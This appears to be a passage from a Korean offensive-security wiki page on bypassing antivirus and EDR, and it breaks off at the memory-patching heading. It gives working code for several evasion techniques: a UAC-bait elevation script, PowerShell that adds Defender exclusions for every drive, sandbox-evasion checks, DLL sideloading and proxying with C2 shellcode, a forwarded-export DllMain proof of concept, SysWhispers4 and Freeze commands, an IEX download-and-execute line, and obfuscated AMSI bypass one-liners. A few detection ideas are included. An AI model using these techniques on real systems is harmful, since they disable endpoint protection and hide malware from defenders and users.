# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>백신(AV) 우회

{{#include ../banners/hacktricks-training.md}}

**이 페이지는 처음에** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Defender 중지

- [defendnot](https://github.com/es3n1n/defendnot): Windows Defender가 작동하지 않도록 하는 도구입니다.
- [no-defender](https://github.com/es3n1n/no-defender): 다른 백신인 척해 Windows Defender가 작동하지 않도록 하는 도구입니다.
- [관리자 권한으로 Defender 비활성화](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Defender를 변조하기 전 설치 프로그램으로 위장한 UAC 유도

게임 치트로 위장한 공개 로더는 서명되지 않은 Node.js/Nexe 설치 프로그램 형태로 배포되는 경우가 많으며, 먼저 **사용자에게 권한 상승을 요청**한 다음 Defender를 무력화합니다. 과정은 간단합니다:

1. `net session`으로 관리자 권한인지 확인합니다. 이 명령은 호출자에게 관리자 권한이 있을 때만 성공하므로, 실패하면 로더가 일반 사용자 권한으로 실행 중임을 의미합니다.
2. 원래 명령줄을 유지하면서 `RunAs` 동사로 즉시 다시 실행해 예상된 UAC 동의 프롬프트를 표시합니다.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

피해자는 이미 “크랙” 소프트웨어를 설치한다고 믿고 있으므로 대개 프롬프트를 수락합니다. 그 결과 악성코드는 Defender 정책을 변경하는 데 필요한 권한을 얻습니다.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>모든 드라이브 문자에 대한 일괄 `MpPreference` 제외

권한 상승 후 GachiLoader 유형의 공격 체인은 서비스를 완전히 비활성화하는 대신 Defender의 사각지대를 최대화합니다. 로더는 먼저 GUI 감시 프로세스(`taskkill /F /IM SecHealthUI.exe`)를 종료한 다음 **매우 광범위한 제외 항목**을 추가해 모든 사용자 프로필, 시스템 디렉터리, 이동식 디스크를 검사할 수 없게 만듭니다:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

주요 관찰 사항:

- 이 루프는 탑재된 모든 파일 시스템(D:\, E:\, USB 스틱 등)을 순회하므로 **디스크 어디에든 나중에 저장되는 페이로드가 모두 무시됩니다**.
- `.sys` 확장자 제외는 향후를 대비한 것입니다. 공격자는 나중에 Defender를 다시 건드리지 않고 서명되지 않은 드라이버를 로드할 수 있는 선택지를 남겨 둡니다.
- 모든 변경 사항은 `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions` 아래에 적용되므로, 후속 단계에서 제외 항목이 유지되는지 확인하거나 UAC를 다시 띄우지 않고도 항목을 추가할 수 있습니다.

Defender 서비스를 중지하지 않으므로, 피상적인 상태 점검에서는 “백신 활성”으로 계속 표시되지만 실제 실시간 검사는 해당 경로를 전혀 검사하지 않습니다.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**백신 회피 방법론**

현재 백신은 파일의 악성 여부를 확인할 때 정적 탐지와 동적 분석을 비롯한 다양한 방법을 사용하며, 고급 EDR은 행위 분석도 수행합니다.

### <span class="translation-source-anchor" id="static-detection"></span>**정적 탐지**

정적 탐지는 바이너리나 스크립트에서 알려진 악성 문자열 또는 바이트 배열을 찾아 표시하고, 파일 자체에서 정보(예: 파일 설명, 회사 이름, 디지털 서명, 아이콘, 체크섬 등)를 추출하는 방식으로 이루어집니다. 따라서 이미 알려진 공개 도구를 사용하면 더 쉽게 적발될 수 있습니다. 해당 도구는 이미 분석되어 악성으로 표시되었을 가능성이 높기 때문입니다. 이러한 유형의 탐지를 피하는 방법은 몇 가지가 있습니다:

- **암호화**

바이너리를 암호화하면 AV가 프로그램을 탐지할 수 없지만, 프로그램을 복호화해 메모리에서 실행할 로더가 필요합니다.

- **난독화**

때로는 바이너리나 스크립트의 문자열 몇 개만 바꿔도 AV 탐지를 피할 수 있지만, 난독화하려는 대상에 따라 시간이 많이 걸릴 수 있습니다.

- **맞춤 도구**

자체 도구를 개발하면 알려진 악성 시그니처가 없겠지만, 많은 시간과 노력이 필요합니다.

> [!TIP]
> Windows Defender의 정적 탐지를 확인하는 좋은 방법은 [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck)를 사용하는 것입니다. 이 도구는 파일을 여러 세그먼트로 나눈 다음 Defender에 각 세그먼트를 개별적으로 검사하도록 합니다. 이렇게 하면 바이너리에서 어떤 문자열이나 바이트가 탐지 대상으로 표시되는지 정확히 알 수 있습니다.

실용적인 AV 회피에 관한 이 [YouTube 재생목록](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf)을 꼭 확인해 보시기 바랍니다.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>정적 분류기를 위한 오프라인 PE 특성 테스트

패킹되거나 암호화된 페이로드의 바이트는 정적 분류기에 입력되는 요소 중 하나일 뿐입니다. EMBER2024는 가져오기, 내보내기, 섹션, 헤더, Authenticode 데이터 등 PE 특성을 추출합니다.<sup>[[48]](#references)</sup> 한 로더 실험에서는 정상적으로 보이는 가져오기를 141개 추가하자 EMBER2024 악성 점수가 93% 낮아진 반면, 맬웨어와 관련된 가져오기는 점수를 높였습니다. 이는 해당 모델과 샘플에서 얻은 결과일 뿐, 특정 AV/EDR 제품을 확실히 우회할 수 있다는 뜻은 아닙니다.<sup>[[50]](#references)</sup>

승인된 로더 테스트에서는 페이로드와 실행 경로를 동일하게 유지하고, 각 변형에서 변경하려는 빌드 변수 하나만 바꾼 뒤 오프라인에서 점수를 비교하세요. 빌드 변경은 둘 이상의 특성 그룹에 영향을 줄 수 있으므로 결과 PE 특성을 살펴보세요.<sup>[[49]](#references)[[50]](#references)</sup> 의도한 가져오기를 IAT에 유지하려면 선택한 Win32 API를 도달 가능한 코드에서 호출하세요. 선택 항목을 바꾸고 빌드마다 호출 지점을 분산하세요. 고정된 위장 함수를 만들면 시그니처로 식별될 수 있습니다. 이 실험에서는 유효한 코드 서명, 내보내기 항목, 그리고 `.pdata`의 크기를 늘리는 함수가 많을수록 점수가 낮아진다고 보고했습니다. 유효하지 않은 서명은 영향이 거의 없었고, `.pdata`의 영향도 미미했습니다.<sup>[[50]](#references)</sup>

`thrember` 패키지는 특성 추출 및 벤치마크 모델을 제공합니다. 설치한 뒤 기존 `models` 디렉터리를 사용해 `thrember.download_models("models")`를 실행하고, 상위 디렉터리에서 스코어러를 실행하세요. 다운로드 도우미가 현재 작업 디렉터리를 변경합니다. PE 분류기는 빌드 파일을 검사 서비스에 제출하지 않고도 디렉터리 단위로 점수를 매길 수 있습니다.<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

비교하는 동안 모델과 특성 추출기의 버전을 고정하세요. 오프라인 점수가 낮아졌다는 것은 이 분류기가 변경된 바이너리에 어떻게 반응하는지만 보여줍니다. 행동 분석이나 에뮬레이션, 또는 공급업체의 다른 모델을 우회한다는 뜻은 아닙니다.<sup>[[49]](#references)[[50]](#references)</sup> [가상화된 페이로드에서 빌드별 다형성과 외부 바이너리 위장](virtualized-payload-execution.md#camouflaging-the-outer-go-executable)에 관해서는 별도의 실행 모델을 참조하세요.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**동적 분석**

동적 분석은 AV가 샌드박스에서 바이너리를 실행하고 악의적인 활동(예: 브라우저 비밀번호를 복호화해 읽으려는 시도, LSASS 미니덤프 수행 등)이 있는지 감시하는 방식입니다. 이 부분은 다루기가 조금 까다로울 수 있지만, 샌드박스를 회피하기 위해 할 수 있는 몇 가지 방법을 소개합니다.

- **실행 전에 대기** 구현 방식에 따라 AV의 동적 분석을 우회하는 좋은 방법이 될 수 있습니다. AV는 사용자의 작업 흐름을 방해하지 않도록 파일을 검사하는 시간이 매우 짧습니다. 따라서 오래 대기하도록 하면 바이너리 분석을 방해할 수 있습니다. 문제는 구현 방식에 따라 많은 AV 샌드박스가 대기 시간을 그냥 건너뛸 수 있다는 점입니다.
- **컴퓨터 리소스 확인** 샌드박스는 일반적으로 사용할 수 있는 리소스가 매우 적습니다(예: RAM 2GB 미만). 그렇지 않으면 사용자의 컴퓨터 속도를 저하시킬 수 있기 때문입니다. CPU 온도나 팬 속도를 확인하는 등 창의적인 방법을 시도할 수도 있습니다. 샌드박스에 모든 기능이 구현되어 있는 것은 아니니까요.
- **컴퓨터별 확인** "contoso.local" 도메인에 가입된 워크스테이션을 사용하는 사용자를 대상으로 하려면, 컴퓨터의 도메인을 확인해 지정한 도메인과 일치하는지 살펴볼 수 있습니다. 일치하지 않으면 프로그램을 종료하도록 만들 수 있습니다.

Microsoft Defender 샌드박스의 컴퓨터 이름은 HAL9TH인 것으로 알려져 있습니다. 따라서 악성코드가 실행되기 전에 컴퓨터 이름을 확인할 수 있습니다. 이름이 HAL9TH와 일치하면 Defender 샌드박스 안에 있다는 뜻이므로 프로그램을 종료하도록 만들 수 있습니다.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>출처: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

샌드박스에 대응하는 방법에 관한 [@mgeeky](https://twitter.com/mariuszbit)의 유용한 팁 몇 가지

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Red Team VX Discord</a> #malware-dev 채널</p></figcaption></figure>

이 게시물에서 앞서 말했듯이, **공개 도구**는 결국 **탐지됩니다**. 그러니 스스로에게 다음과 같이 물어봐야 합니다.

예를 들어 LSASS를 덤프하려는 경우, **정말 mimikatz를 사용해야 할까요**? 아니면 덜 알려진 다른 프로젝트를 사용해 LSASS를 덤프할 수 있을까요?

아마 후자가 정답일 것입니다. mimikatz를 예로 들면, AV와 EDR이 가장 많이 탐지하는 악성코드 중 하나이며, 어쩌면 가장 많이 탐지되는 악성코드일 수도 있습니다. 프로젝트 자체는 매우 훌륭하지만 AV를 우회하도록 만드는 작업은 악몽에 가깝습니다. 따라서 원하는 작업을 수행할 수 있는 대안을 찾아보세요.

> [!TIP]
> 회피를 위해 페이로드를 수정할 때는 Defender에서 **자동 샘플 제출을 끄고** , 장기적으로 회피를 달성하는 것이 목표라면 제발, 정말로 **VIRUSTOTAL에 업로드하지 마세요** . 특정 AV가 페이로드를 탐지하는지 확인하려면 VM에 AV를 설치하고 자동 샘플 제출을 끈 다음, 결과에 만족할 때까지 그 환경에서 테스트하세요.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE와 DLL

가능하다면 언제나 **회피를 위해 DLL 사용을 우선하세요**. 경험상 DLL 파일은 일반적으로 탐지 및 분석 빈도가 **훨씬 낮습니다** . 따라서 페이로드를 DLL로 실행할 방법이 있다면, 일부 경우에 탐지를 피하는 아주 간단한 방법이 될 수 있습니다.

이 이미지에서 볼 수 있듯이 Havoc의 DLL 페이로드는 antiscan.me에서 탐지율이 4/26인 반면, EXE 페이로드의 탐지율은 7/26입니다.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>antiscan.me에서 일반 Havoc EXE 페이로드와 일반 Havoc DLL을 비교한 결과</p></figcaption></figure>

이제 DLL 파일을 사용해 훨씬 더 은밀하게 동작할 수 있는 몇 가지 방법을 소개하겠습니다.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL 사이드로딩 및 프록시

**DLL 사이드로딩**은 로더가 사용하는 DLL 검색 순서를 이용해 피해 애플리케이션과 악성 페이로드를 같은 위치에 배치하는 방식입니다.

[Siofra](https://github.com/Cybereason/siofra)와 다음 PowerShell 스크립트를 사용해 DLL 사이드로딩에 취약한 프로그램을 확인할 수 있습니다.

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

이 명령은 "C:\Program Files\\" 내에서 DLL 하이재킹에 취약한 프로그램 목록과 해당 프로그램이 로드하려고 하는 DLL 파일을 출력합니다.

직접 **DLL 하이재킹/사이드로딩이 가능한 프로그램을 찾아보시길 강력히 권장합니다**. 제대로 수행하면 이 기법은 상당히 은밀하지만, 공개적으로 알려진 DLL 사이드로딩 가능 프로그램을 사용하면 쉽게 적발될 수 있습니다.

프로그램이 로드하려는 이름의 악성 DLL을 배치하기만 해서는 페이로드가 실행되지 않습니다. 프로그램은 해당 DLL에 특정 함수가 있을 것으로 예상하기 때문입니다. 이 문제를 해결하기 위해 **DLL 프록시/포워딩**이라는 기법을 사용하겠습니다.

**DLL 프록시**는 프로그램이 프록시(악성) DLL에 보내는 호출을 원본 DLL로 전달하므로, 프로그램의 기능을 유지하면서 페이로드 실행을 처리할 수 있습니다.

[SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) 프로젝트를 [@flangvik](https://twitter.com/Flangvik/)에서 가져와 사용하겠습니다.

제가 따른 단계는 다음과 같습니다:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

마지막 명령을 실행하면 DLL 소스 코드 템플릿과 이름이 변경된 원본 DLL, 이렇게 두 파일이 생성됩니다.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

결과는 다음과 같습니다:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

[SGN](https://github.com/EgeBalci/sgn)으로 인코딩한 셸코드와 프록시 DLL 모두 [antiscan.me](https://antiscan.me)에서 탐지율이 0/26입니다! 성공이라고 할 만하네요.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> [S3cur3Th1sSh1t의 트위치 VOD](https://www.twitch.tv/videos/1644171543)에서 DLL 사이드로딩을 다룬 내용을 시청하고, 더 자세한 설명은 [ippsec의 동영상](https://www.youtube.com/watch?v=3eROsG_WNpE)도 보시길 **강력히 권장합니다** .

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>포워딩된 내보내기 악용(ForwardSideLoading)

Windows PE 모듈은 실제로 "포워더"인 함수를 내보낼 수 있습니다. 코드 위치를 가리키는 대신, 내보내기 항목에 `TargetDll.TargetFunc` 형식의 ASCII 문자열이 들어 있습니다. 호출자가 해당 내보내기를 확인하면 Windows 로더는 다음을 수행합니다:

- 아직 로드되지 않았다면 `TargetDll`을 로드합니다.
- 해당 모듈에서 `TargetFunc`을 확인합니다.

이해해야 할 주요 동작:
- `TargetDll`이 KnownDLL이면 보호된 KnownDLLs 네임스페이스(예: ntdll, kernelbase, ole32)에서 제공됩니다.<sup>[[15]](#references)</sup>
- `TargetDll`이 KnownDLL이 아니면 일반 DLL 검색 순서가 사용되며, 여기에는 포워딩을 수행하는 모듈의 디렉터리도 포함됩니다.

이를 통해 간접적인 사이드로딩 기법을 사용할 수 있습니다. 함수가 KnownDLL이 아닌 모듈 이름으로 포워딩되는 서명된 DLL을 찾은 다음, 해당 서명된 DLL과 함께 포워딩 대상 모듈과 정확히 같은 이름의 공격자 제어 DLL을 같은 위치에 둡니다. 포워딩된 내보내기가 호출되면 로더가 포워딩을 확인하고 같은 디렉터리에서 DLL을 로드하여 DllMain을 실행합니다.<sup>[[13]](#references)</sup>

Windows 11에서 관찰된 예:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

`NCRYPTPROV.dll`은 KnownDLL이 아니므로 일반 검색 순서를 통해 확인됩니다.

개념 증명(복사하여 붙여넣기):
1) 서명된 시스템 DLL을 쓰기 가능한 폴더에 복사합니다.
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) 같은 폴더에 악성 `NCRYPTPROV.dll`을 배치합니다. 코드 실행에는 간단한 DllMain만 있으면 됩니다. DllMain을 실행하기 위해 포워딩되는 함수를 구현할 필요는 없습니다.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) 서명된 LOLBin으로 포워딩을 트리거합니다:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

관찰된 동작:
- rundll32(서명됨)가 side-by-side `keyiso.dll`(서명됨)을 로드합니다.
- `KeyIsoSetAuditingInterface`를 확인하는 동안 로더는 포워딩을 따라 `NCRYPTPROV.SetAuditingInterface`로 이동합니다.
- 그런 다음 로더는 `C:\test`에서 `NCRYPTPROV.dll`을 로드하고 해당 `DllMain`을 실행합니다.
- `SetAuditingInterface`가 구현되어 있지 않으면 `DllMain`이 이미 실행된 후에야 "missing API" 오류가 발생합니다.

조사 팁:
- 대상 모듈이 KnownDLL이 아닌 포워딩된 내보내기에 집중하세요. KnownDLL은 `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`에 나열되어 있습니다.
- 다음과 같은 도구를 사용해 포워딩된 내보내기를 열거할 수 있습니다:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- 후보를 검색하려면 Windows 11 포워더 인벤토리를 참조하세요: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

탐지/방어 아이디어:
- LOLBin(예: rundll32.exe)이 비시스템 경로에서 서명된 DLL을 로드한 다음, 해당 디렉터리에서 같은 기본 이름을 가진 비-KnownDLL을 로드하는지 모니터링합니다.
- 다음과 같은 프로세스/모듈 체인에 경고를 설정합니다: `rundll32.exe` → 비시스템 `keyiso.dll` → 사용자 쓰기 가능 경로의 `NCRYPTPROV.dll`
- 코드 무결성 정책(WDAC/AppLocker)을 적용하고 애플리케이션 디렉터리에서 쓰기+실행을 거부합니다.

## <span class="translation-source-anchor" id="freeze"></span>[**동결**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Freeze를 사용하면 셸코드를 은밀하게 로드하고 실행할 수 있습니다.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> 회피는 고양이와 쥐의 게임일 뿐입니다. 오늘 통하는 방법이 내일은 탐지될 수 있으므로, 한 가지 도구에만 의존하지 말고 가능하다면 여러 회피 기법을 연계해 보세요.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>직접/간접 시스템 호출 및 SSN 확인(SysWhispers4)

EDR은 흔히 `ntdll.dll` 시스템 호출 스텁에 **사용자 모드 인라인 후크**를 설치합니다. 이러한 후크를 우회하려면 올바른 **SSN** (시스템 서비스 번호)을 로드하고 후크가 설치된 내보내기 진입점을 실행하지 않은 채 커널 모드로 전환하는 **직접** 또는 **간접** 시스템 호출 스텁을 생성할 수 있습니다.<sup>[[32]](#references)</sup>

**호출 옵션:**
- **직접(내장형)**: 생성된 스텁에 `syscall`/`sysenter`/`SVC #0` 명령을 내보냅니다(`ntdll` 내보내기 적중 없음).
- **간접**: 기존 `ntdll` 내부의 `syscall` 가젯으로 점프해 커널 전환이 `ntdll`에서 시작된 것처럼 보이게 합니다(휴리스틱 탐지 회피에 유용). **무작위 간접 방식**은 호출마다 풀에서 가젯을 선택합니다.
- **에그 헌트**: 디스크에 정적 `0F 05` opcode 시퀀스를 포함하지 않고, 런타임에 시스템 호출 시퀀스를 확인합니다.

**후킹 방지 SSN 확인 전략:**
- **FreshyCalls(VA 정렬)**: 스텁 바이트를 읽는 대신 시스템 호출 스텁을 가상 주소순으로 정렬해 SSN을 추론합니다.
- **SyscallsFromDisk**: 깨끗한 `\KnownDlls\ntdll.dll`을 매핑하고, 해당 파일의 `.text`에서 SSN을 읽은 다음 매핑을 해제합니다(메모리에 있는 모든 후킹 우회).
- **RecycledGate**: VA순 SSN 추론과 스텁이 깨끗할 때의 opcode 검증을 결합하고, 후킹된 경우 VA 추론으로 대체합니다.
- **하드웨어 중단점**: `syscall` 명령에 DR0을 설정하고 VEH를 사용해 런타임에 `EAX`에서 SSN을 캡처하므로, 후킹된 바이트를 파싱할 필요가 없습니다.

SysWhispers4 사용 예:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

SSN을 확인하기 위해 깨끗한 x64 `ntdll` 시스템 호출 내보내기를 파싱할 때는 `4C 8B D1 B8`(`mov r10, rcx; mov eax, imm32`)와 이 시퀀스 앞에 `F3 0F 1E FA`(`endbr64`)가 붙은 경우를 모두 허용합니다. 후자는 CET 프리픽스가 붙은 스텁입니다. SSN이 항상 한 고정 오프셋에 있다고 가정하는 파서는 이를 놓치게 됩니다. 간접 시스템 호출 초기화에 실패해 로더가 `GetProcAddress`로 대체하면, 해당 내보내기를 통한 호출에서 사용자 모드 후킹을 다시 만날 수 있습니다.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>`tprtdll.dll`의 대체 시스템 호출 내보내기

프로젝트에 따르면 `tprtdll.dll`은 Windows 11 빌드 26100 이상에서 `C:\Windows\System32\`에 있는 Microsoft 서명 DLL입니다. 이 DLL은 `ntdll.dll`과 별도의 코드 주소를 사용하므로, `ntdll` 시스템 호출 진입점만 패치하는 후킹은 이에 대응하는 `tprtdll` 스텁을 패치하지 않습니다. 위의 SSN 확인 방법과 달리, 이 접근법은 `tprtdll.dll`을 로드하고 `GetProcAddress`를 통해 사용 가능한 `Nt*` 또는 `Zw*` 내보내기를 직접 호출합니다. DLL과 필요한 내보내기가 존재하는지 확인하고 적절한 NT 함수 프로토타입을 사용하세요.<sup>[[55]](#references)</sup>

자기 프로세스 주입 PoC는 `tprtdll!NtAllocateVirtualMemoryEx`를 사용해 RW 메모리를 할당하고, `memcpy`로 바이트를 복사한 뒤, `tprtdll!ZwProtectVirtualMemory`를 사용해 영역을 RX로 변경하고 `tprtdll!RtlCreateUserThread`로 스레드를 시작합니다.<sup>[[56]](#references)</sup> 프로세스 간 변형에는 접근 가능한 대상 프로세스 핸들이 필요하며, 복사에는 `WriteProcessMemory`를 사용합니다.<sup>[[57]](#references)</sup> 프로젝트의 내보내기 목록에는 `NtOpenProcess`, `NtWriteVirtualMemory`, `NtCreateThreadEx`가 없으므로, 모든 주입 작업에 대체 내보내기를 사용할 수 있는 것은 아닙니다.<sup>[[55]](#references)</sup>

이 PoC만으로는 내보내기를 `tprtdll`에서 확인했다는 이유만으로 `RtlCreateUserThread`가 직접 시스템 호출 스텁이라거나 내부 호출이 `ntdll` 후킹을 피한다고 입증되지 않습니다.<sup>[[56]](#references)</sup> 프로세스 간 예제에는 주입기에서 확인한 `WinExec` 및 `ExitThread` 주소도 포함됩니다. 예제의 페이로드가 작동하려면 해당 주소가 대상 프로세스에서도 유효해야 합니다.<sup>[[57]](#references)</sup>

이 방법은 해당 `ntdll` 내보내기에만 적용된 후킹을 우회할 뿐이며, 커널 수준 모니터링에서 시스템 호출을 숨기지는 않습니다.<sup>[[55]](#references)</sup> 원격 쓰기와 새 스레드 생성을 피하는 주입 방식을 보려면 [스레드 이름 호출 및 대기 중인 스레드 하이재킹](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md)을 참조하세요.

## <span class="translation-source-anchor" id="amsi-anti-malware-scan-interface"></span>AMSI(맬웨어 방지 검색 인터페이스)

AMSI는 "[파일리스 맬웨어](https://en.wikipedia.org/wiki/Fileless_malware)"를 방지하기 위해 만들어졌습니다. 초기에는 AV가 **디스크에 있는 파일**만 검사할 수 있었기 때문에, 페이로드를 **메모리에서 직접** 실행할 수만 있다면 AV는 가시성이 부족해 이를 막을 수 없었습니다.

AMSI 기능은 Windows의 다음 구성 요소에 통합되어 있습니다.

- 사용자 계정 컨트롤(UAC, EXE·COM·MSI 또는 ActiveX 설치의 권한 상승)
- PowerShell(스크립트, 대화형 사용 및 동적 코드 평가)
- Windows 스크립트 호스트(wscript.exe 및 cscript.exe)
- JavaScript 및 VBScript
- Office VBA 매크로

이를 통해 바이러스 백신 솔루션은 스크립트 내용을 복호화 및 난독화 해제된 형태로 노출하여 스크립트 동작을 검사할 수 있습니다.

`IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Recon/PowerView.ps1')`을 실행하면 Windows Defender에서 다음과 같은 경고가 표시됩니다.

<figure><img src="../images/image (1135).png" alt=""><figcaption></figcaption></figure>

앞에 `amsi:`를 붙인 다음 스크립트를 실행한 실행 파일의 경로를 표시한다는 점에 주목하세요. 이 경우에는 powershell.exe입니다.

디스크에 파일을 저장하지 않았지만 AMSI 때문에 메모리 내에서 실행한 코드가 탐지되었습니다.

또한 **.NET 4.8**부터 C# 코드도 AMSI를 거쳐 실행됩니다. 이는 메모리 내 실행에 `Assembly.Load(byte[])`를 사용하는 경우에도 적용됩니다. 따라서 AMSI를 피하면서 메모리 내에서 실행하려면 이전 버전의 .NET(예: 4.7.2 이하)을 사용하는 것이 좋습니다.

AMSI를 우회하는 방법은 몇 가지가 있습니다.

- **난독화**

AMSI는 주로 정적 탐지를 사용하므로, 로드하려는 스크립트를 수정하면 탐지를 피하는 데 도움이 될 수 있습니다.

하지만 AMSI는 여러 계층으로 난독화된 스크립트도 난독화를 해제할 수 있으므로, 난독화 방식에 따라서는 좋지 않은 선택일 수 있습니다. 따라서 우회가 그리 간단하지만은 않습니다. 다만 때로는 변수 이름 몇 개만 바꾸면 충분할 수 있으므로, 어느 정도 탐지 대상이 되었는지에 따라 달라집니다.

- **AMSI 우회**

AMSI는 DLL을 powershell(또한 cscript.exe, wscript.exe 등) 프로세스에 로드하는 방식으로 구현되므로, 권한이 낮은 사용자로 실행 중이어도 쉽게 변조할 수 있습니다. AMSI 구현상의 이러한 결함으로 인해 연구자들은 AMSI 검사를 우회하는 여러 방법을 찾아냈습니다.

**오류 강제 발생**

AMSI 초기화(amsiInitFailed)를 강제로 실패시키면 현재 프로세스에 대한 검사가 시작되지 않습니다. 이 방법은 처음에 [Matt Graeber](https://twitter.com/mattifestation)가 공개했으며, Microsoft는 광범위한 사용을 막기 위해 탐지 시그니처를 개발했습니다.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

PowerShell 코드 한 줄이면 현재 PowerShell 프로세스에서 AMSI를 사용할 수 없게 만들 수 있었습니다. 물론 이 줄은 AMSI 자체에 탐지되었으므로, 이 기법을 사용하려면 일부 수정이 필요합니다.

여기 [Github Gist](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db)에서 가져온 수정된 AMSI 우회 코드를 소개합니다.

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

이 게시물이 공개되면 이 코드도 탐지될 가능성이 높다는 점을 명심하세요. 탐지되지 않는 것이 목표라면 코드를 공개하지 않는 편이 좋습니다.

**메모리 패치**

